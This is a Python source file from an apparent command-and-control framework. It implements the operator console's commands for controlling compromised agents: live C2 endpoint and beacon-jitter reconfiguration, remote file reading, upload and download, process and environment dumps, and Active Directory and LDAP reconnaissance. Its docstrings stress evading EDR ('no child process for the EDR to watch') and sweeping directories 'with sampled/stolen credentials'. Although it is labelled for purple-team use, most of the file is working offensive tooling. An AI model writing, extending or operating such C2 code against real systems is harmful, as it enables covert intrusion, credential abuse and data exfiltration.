"""Agent-session commands for the Cube console (mixin).

Every command that talks to a connected agent through compiled templates
(agents/builtins/<platform>/*.cube) or wrappers/ lives here:
pwd/cd/ls, cat/grep, id/uptime/netstat/modules, the recon trio dns/ad/ldap,
vm introspection, the live c2 profile editor, fs policy toggles, and the
upload/download transfers. The console core (server/cube_console.py) keeps
navigation, sessions, job plumbing and runbc; this mixin only adds the
agent-facing builtins, same 900-line file-size cap as the rest.
"""

from __future__ import annotations

import queue
import shlex
import time
from pathlib import Path
from typing import List, Optional

from cube_core import REPO_ROOT, Agent, C, _compile_template


class AgentCommandsMixin:
    """Template-backed agent builtins (see agents/builtins/ and wrappers/)."""

    # ---- builtins (compiled templates) -------------------------------------

    def _tpl(self, a: Agent, name: str) -> Path:
        """Resolve a builtin template for the agent's platform: the
        platform dir (linux|win) first, then the shared all/ dir
        (builtins that run on both, VM-only or runtime-branched)."""
        base = REPO_ROOT / "agents" / "builtins"
        plat_dir = {"linux": "linux", "windows": "win"}.get(a.platform, "linux")
        plat_tpl = base / plat_dir / f"{name}.cube"
        if plat_tpl.exists():
            return plat_tpl
        return base / "all" / f"{name}.cube"

    def _tpl_job(self, name: str, desc: str = "", **subs: str) -> None:
        """The ceremony shared by every simple template builtin: compile
        one agents/builtins/<platform> template, dispatch it to the
        current agent and follow its output in the foreground."""
        a = self._require_agent()
        if not a:
            return
        label = desc or name
        tpl = self._tpl(a, name)
        if not tpl.exists():
            # the platform filter should keep this unreachable from TAB,
            # but a typed-in command must fail cleanly, not traceback
            print(f"{C.RED}{name}: no builtin for platform "
                  f"'{a.platform}'{C.RESET}")
            return
        bc = _compile_template(tpl, **subs)
        jid = a.enqueue_bc(bc, label)
        print(f"{C.DIM}[job {jid}] {label}{C.RESET}")
        self.do_fg(str(jid))

    def do_pwd(self, arg: str) -> None:
        """pwd

Print current working directory (agent-side)."""
        self._tpl_job("pwd")

    def do_c2(self, arg: str) -> None:
        """c2 [show|set host <h>|set port <p>|set transport <tcp|http> [port]|set poll <ms>|set jitter <ms>]

Show or reconfigure the agent's live C2 profile (config store category
"C2"). Changes apply on the next poll/beacon cycle; changing the transport,
host or port causes an immediate reconnect/beacon to the new endpoint.

- `c2` or `c2 show`            print the live profile (agent-side)
- `c2 set host 10.0.0.5`       point the agent at another C2 host
- `c2 set port 9090`           ... another port
- `c2 set transport http 9080` switch to HTTP beacons (optionally port too)
- `c2 set transport tcp`       back to the persistent TCP protocol
- `c2 set poll 1000`           base beacon interval, ms
- `c2 set jitter 250` (or `c2 jitter 250`) random extra delay, ms"""
        a = self._require_agent()
        if not a:
            return
        parts = shlex.split(arg)
        cmd = parts[0] if parts else "show"

        if cmd == "show":
            self._tpl_job("c2get", desc="c2 show")
            return

        if cmd == "jitter":
            parts = ["set", "jitter"] + parts[1:]
            cmd = "set"

        if cmd != "set" or len(parts) < 3:
            print("usage: c2 [show]")
            print("       c2 set host <host>")
            print("       c2 set port <port>")
            print("       c2 set transport <tcp|http> [port]")
            print("       c2 set poll <ms>")
            print("       c2 set jitter <ms>")
            return
        if parts[1] not in ("host", "port", "transport", "poll", "jitter"):
            print(f"{C.RED}unknown key: {parts[1]}{C.RESET} "
                  f"(host|port|transport|poll|jitter)")
            return

        if parts[1] == "transport":
            mode = parts[2].lower()
            if mode not in ("tcp", "http", "https"):
                print(f"{C.RED}transport must be tcp, http or https{C.RESET}")
                return
            if len(parts) >= 4 and parts[3].isdigit():
                # New endpoint + transport switched atomically in ONE job:
                # two separate jobs would leave the agent speaking TCP to
                # the HTTP listener (or the reverse) between the two
                # updates, and it would hang on that connection.
                self._send_module(True, f"c2set BOTH {parts[3]} {mode}")
            else:
                print(f"{C.RED}switching transport needs the new beacon port{C.RESET}")
                print("       e.g. c2 set transport http 9080")
                print("       (the TCP console port and the HTTP beacon port differ,)")
                print("        so the agent must switch endpoint and transport at once)")
            return

        key = {"host": "HOST", "port": "PORT", "poll": "POLL",
               "jitter": "JITR"}[parts[1]]
        if key in ("POLL", "JITR") and not parts[2].isdigit():
            print(f"{C.RED}{parts[1]} expects a number of milliseconds{C.RESET}")
            return
        self._send_module(True, f"c2set {key} {parts[2]}")

    def do_sleep(self, arg: str) -> None:
        """sleep <seconds> [<jitter%>]

Set the agent's beacon interval, the classic C2 way: seconds plus an
optional jitter PERCENT (0-100) of that interval. Applied atomically in
ONE job (one poll cycle). Examples:

- `sleep 30`        beacon every 30 s, keep the current jitter
- `sleep 5 0`       fast loop, no jitter
- `sleep 120 20`    every ~2 min, +/- 24 s
- `sleep`           show the live profile (same as `c2 show`)"""
        a = self._require_agent()
        if not a:
            return
        parts = shlex.split(arg)
        if not parts:
            self._tpl_job("c2get", desc="c2 show")
            return
        try:
            secs = float(parts[0])
        except ValueError:
            print(f"{C.RED}sleep: <seconds> must be a number{C.RESET}")
            return
        if secs <= 0 or secs > 86400:
            print(f"{C.RED}sleep: <seconds> must be in (0, 86400]{C.RESET}")
            return
        jitter_pct = 0.0
        if len(parts) >= 2:
            try:
                jitter_pct = float(parts[1])
            except ValueError:
                print(f"{C.RED}sleep: <jitter%> must be a number{C.RESET}")
                return
            if jitter_pct < 0 or jitter_pct > 100:
                print(f"{C.RED}sleep: <jitter%> must be in [0, 100]{C.RESET}")
                return
        poll_ms = int(round(secs * 1000))
        jitter_ms = int(round(poll_ms * jitter_pct / 100.0))
        # keep the CURRENT jitter when only seconds are given: ask the
        # wrapper to leave JITR untouched when the value is negative
        if len(parts) == 1:
            self._send_module(True, f"c2set SLEEP {poll_ms} -1")
        else:
            self._send_module(True, f"c2set SLEEP {poll_ms} {jitter_ms}")

    # ---- convenience builtins backed by wrappers/ -------------------------

    def _shortcut(self, modname: str, extra_args: str = "") -> None:
        """Run wrappers/<modname> foreground as if it were a console builtin."""
        arg = modname + (" " + extra_args if extra_args else "")
        arg = arg.strip()
        self._send_module(True, arg)

    def do_ps(self, arg: str) -> None:
        """ps [aux|ef|...]

List running processes (wrappers/ps, forwarded arguments go to `ps`)."""
        self._shortcut("ps", arg)

    def do_whoami(self, arg: str) -> None:
        """whoami

Print the current user (wrappers/whoami)."""
        self._shortcut("whoami")

    def do_env(self, arg: str) -> None:
        """env

Dump the agent's environment variables (wrappers/env)."""
        self._shortcut("env")

    def do_hostname(self, arg: str) -> None:
        """hostname

Print the machine name (wrappers/hostname)."""
        self._shortcut("hostname")

    # ---- file / introspection builtins (templates in agents/builtins/) ---

    def do_cat(self, arg: str) -> None:
        """cat <remote_path>

Print a whole file from the agent (full dump, no size cap)."""
        a = self._require_agent()
        if not a:
            return
        path = arg.strip().strip('"')
        if not path:
            print("usage: cat <remote_path>")
            return
        self._tpl_job("cat", desc=f"cat {path}", __PATH__=path)

    def do_id(self, arg: str) -> None:
        """id

Print the agent's user identity (uid/gid + names on Linux,
GetUserNameW on Windows) - zero fork."""
        a = self._require_agent()
        if not a:
            return
        self._tpl_job("id")

    def do_uptime(self, arg: str) -> None:
        """uptime

Print uptime and load average (Linux: /proc, Windows: GetTickCount64)."""
        a = self._require_agent()
        if not a:
            return
        self._tpl_job("uptime")

    def do_netstat(self, arg: str) -> None:
        """netstat

List TCP sockets (listening + connected) with state.
Linux: /proc/net/tcp{,6}, Windows: GetExtendedTcpTable."""
        a = self._require_agent()
        if not a:
            return
        self._tpl_job("netstat")

    def do_grep(self, arg: str) -> None:
        """grep <pattern> <remote_path>

Print the lines of a remote file matching a POSIX regex. Zero fork
(the agent's RE_MATCH hostcall does the matching)."""
        a = self._require_agent()
        if not a:
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        if len(parts) != 2:
            print("usage: grep <pattern> <remote_path>")
            return
        pattern, path = parts
        self._tpl_job("grep", desc=f"grep {pattern} {path}",
                      __PATTERN__=pattern, __PATH__=path)

    # ---- network / directory recon builtins (templates in builtins/) ---

    def complete_dns(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        return [t for t in ("a", "srv") if t.startswith(text)]

    def do_dns(self, arg: str) -> None:
        """dns <name> [a|srv] [server]

Resolve a name from the agent WITHOUT nslookup/dig/getent/Resolve-DnsName:
a raw UDP DNS query (A or SRV) via FFI on the agent's own socket. The
nameserver comes from the OS configuration unless [server] is given.
SRV records are the AD recon primitive (_ldap._tcp.dc._msdcs.<domain>)."""
        a = self._require_agent()
        if not a:
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        if not parts:
            print("usage: dns <name> [a|srv] [server]")
            return
        name = parts[0]
        rtype = "a"
        server = ""
        if len(parts) > 1:
            if parts[1] in ("a", "srv"):
                rtype = parts[1]
                if len(parts) > 2:
                    server = parts[2]
            else:
                server = parts[1]
        label = f"dns {name} {rtype}".strip() + (f" {server}" if server else "")
        self._tpl_job("dns", desc=label,
                      __NAME__=name, __TYPE__=rtype, __SERVER__=server)

    def complete_ad(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        return [t for t in ("dc", "users", "groups", "localgroups",
                            "shares", "sessions", "user")
                if t.startswith(text)]

    def do_ad(self, arg: str) -> None:
        """ad [dc|users|groups|localgroups|shares|sessions|user] [arg]

Active Directory recon from the agent, WITHOUT net.exe/nltest/wmic/
PowerShell - raw NetApi32 / directory-configuration reads only:
  dc                       locate the domain controller (DsGetDcName)
  users [dc|server]        account names (domain SAM via a DC, else local)
  groups [dc|server]       domain global groups
  localgroups [server]     local groups of the host
  shares [server]          shared resources
  sessions [server]        WHO is connected right now (prime telemetry)
  user <name>              one account's details
On Linux the command reports the host's own domain-join configuration
(kerberos realm, KDCs, sssd domains, samba workgroup) from plain files."""
        a = self._require_agent()
        if not a:
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        what = parts[0] if parts else "dc"
        who = parts[1] if len(parts) > 1 else ""
        label = f"ad {what}".strip() + (f" {who}" if who else "")
        self._tpl_job("ad", desc=label, __WHAT__=what, __ARG__=who)

    def complete_vm(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        return [t for t in ("stat", "procs", "globals", "mem", "socks",
                            "cfg", "ffi", "hooks", "all") if t.startswith(text)]

    def do_vm(self, arg: str) -> None:
        """vm [stat|procs|globals|mem|socks|cfg|ffi|hooks|all]

Live introspection of the AGENT'S OWN VM (VM_INTROSPECT hostcall, zero
fork): stack/frames depth, loaded procedures, non-nil globals, managed
memory handles, open sockets, the live config store (C2 profile, policy
flags), resolved FFI symbols, and installed FFI dispatch hooks.
Default section: stat.
Debug a beacon that has been running for days straight from the console."""
        a = self._require_agent()
        if not a:
            return
        what = arg.strip() or "stat"
        self._tpl_job("vm", desc=f"vm {what}", __WHAT__=what)

    def do_ldap(self, arg: str) -> None:
        """ldap <base> [<filter>] [host=<host:port>] [bind=<dn>] [pass=<pw>]

Free LDAP search from the agent WITHOUT ldapsearch/python-ldap: the agent
talks to the directory through raw libldap FFI (zero fork). Anonymous when
no bind credentials are given; host defaults to 127.0.0.1:389. Filters
may contain spaces if quoted:
  ldap dc=corp,dc=purple
  ldap ou=people,dc=corp "(objectClass=inetOrgPerson)" bind=cn=admin,dc=corp,dc=purple pass=secret
Purple use: sweep the directory with sampled/stolen credentials from a
legit user session - no child process for the EDR to watch."""
        a = self._require_agent()
        if not a:
            return
        if a.platform not in ("linux",):
            print("ldap: linux builtin for now (wldap32 twin pending)")
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        base = ""
        filt_tokens: List[str] = []
        host = "127.0.0.1"
        port = "389"
        bind = ""
        pw = ""
        for tok in parts:
            if tok.startswith("host="):
                hv = tok[5:]
                if ":" in hv:
                    host, _, port = hv.rpartition(":")
                else:
                    host = hv
            elif tok.startswith("bind="):
                bind = tok[5:]
            elif tok.startswith("pass="):
                pw = tok[5:]
            elif not base:
                base = tok
            else:
                filt_tokens.append(tok)
        if not base:
            print("usage: ldap <base> [<filter>] [host=<h:port>] [bind=<dn>] [pass=<pw>]")
            return
        label = f"ldap {base}" + (f" {' '.join(filt_tokens)}" if filt_tokens else "")
        self._tpl_job("ldap", desc=label,
                      __HOST__=host, __PORT__=port, __BASE__=base,
                      __FILTER__=" ".join(filt_tokens),
                      __BIND__=bind, __PASS__=pw)

    def do_modules(self, arg: str) -> None:
        """modules

List loaded kernel modules (Linux /proc/modules; notice on Windows)."""
        a = self._require_agent()
        if not a:
            return
        self._tpl_job("modules")


    def complete_c2(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        opts = ["show", "set"]
        if text:
            return [o for o in opts if o.startswith(text)]
        return opts

    def do_fs(self, arg: str) -> None:
        """fs on [root] | fs off

Enable/disable agent filesystem access at runtime via config.set("POLY", "FS", ...).

Notes:
- This changes the agent VM policy from inside the VM.
- If you pass a root, it also sets FS root jail via "FSRT".
"""
        a = self._require_agent()
        if not a:
            return
        parts = shlex.split(arg)
        if not parts or parts[0] not in ("on", "off"):
            print("usage: fs on [root] | fs off")
            return
        mode = parts[0]
        root = parts[1] if len(parts) > 1 else ""
        name = "fs_on" if mode == "on" else "fs_off"
        self._tpl_job(name, desc=f"fs {mode}", __ROOT__=root)

    def do_cd(self, arg: str) -> None:
        """cd <path>

Change directory on the agent."""
        a = self._require_agent()
        if not a:
            return
        path = arg.strip().strip('"')
        if not path:
            print("usage: cd <path>")
            return
        if path.startswith("'") and path.endswith("'") and len(path) >= 2:
            path = path[1:-1]
        self._tpl_job("cd", desc=f"cd {path}", __PATH__=path)

    def do_ls(self, arg: str) -> None:
        """ls [path]

List a directory on the agent."""
        a = self._require_agent()
        if not a:
            return
        path = arg.strip().strip('"') or "."
        self._tpl_job("ls", desc=f"ls {path}", __PATH__=path)

    def do_upload(self, arg: str) -> None:
        """upload <local_path> <remote_path>

Upload a local file to the agent."""
        a = self._require_agent()
        if not a:
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        if len(parts) != 2:
            print("usage: upload <local_path> <remote_path>")
            return
        local_p = Path(parts[0]).expanduser()
        remote_p = parts[1]
        if not local_p.exists():
            print("local file not found")
            return
        data = local_p.read_bytes()
        bc = _compile_template(
            self._tpl(a, "upload"),
            __REMOTE__=remote_p,
            __DATA_HEX__=data.hex(),
        )
        jid = a.enqueue_bc(bc, f"upload {local_p} -> {remote_p}")
        print(f"{C.DIM}[job {jid}] upload {local_p.name} ({len(data)} bytes) -> {remote_p}{C.RESET}")
        self.do_fg(str(jid))

    def complete_upload(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        # complete only the first argument (local path)
        parts = line.split()
        if len(parts) <= 2:
            return _complete_path(text)
        return []

    def do_download(self, arg: str) -> None:
        """download <remote_path> <local_path>

Download a remote file from the agent."""
        a = self._require_agent()
        if not a:
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        if len(parts) != 2:
            print("usage: download <remote_path> <local_path>")
            return
        remote_p = parts[0]
        local_p = Path(parts[1]).expanduser()

        # clear any stale payloads
        try:
            while True:
                a.bin_q.get_nowait()
        except queue.Empty:
            pass

        bc = _compile_template(self._tpl(a, "download"), __REMOTE__=remote_p)
        jid = a.enqueue_bc(bc, f"download {remote_p} -> {local_p}")
        print(f"{C.DIM}[job {jid}] download {remote_p} -> {local_p}{C.RESET}")

        # wait for DONE + BINHEX
        t0 = time.time()
        payload: Optional[str] = None
        while True:
            if payload is None:
                try:
                    payload = a.bin_q.get(timeout=0.1)
                except queue.Empty:
                    pass
            if a.is_done(jid) and payload is not None:
                break
            if not self.st.get(a.aid):
                print(f"{C.RED}[agent disconnected during download]{C.RESET}")
                self.cur_agent = None
                return
            if time.time() - t0 > 60.0:
                print(f"{C.RED}(timeout waiting for download){C.RESET}")
                return

        try:
            data = bytes.fromhex(payload)
        except ValueError:
            print("(bad BINHEX payload)")
            return
        local_p.parent.mkdir(parents=True, exist_ok=True)
        local_p.write_bytes(data)
        print(f"saved {len(data)} bytes to {local_p}")

    def complete_download(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        # complete only the second argument (local path)
        parts = line.split()
        if len(parts) == 3:
            return _complete_path(text)
        return []
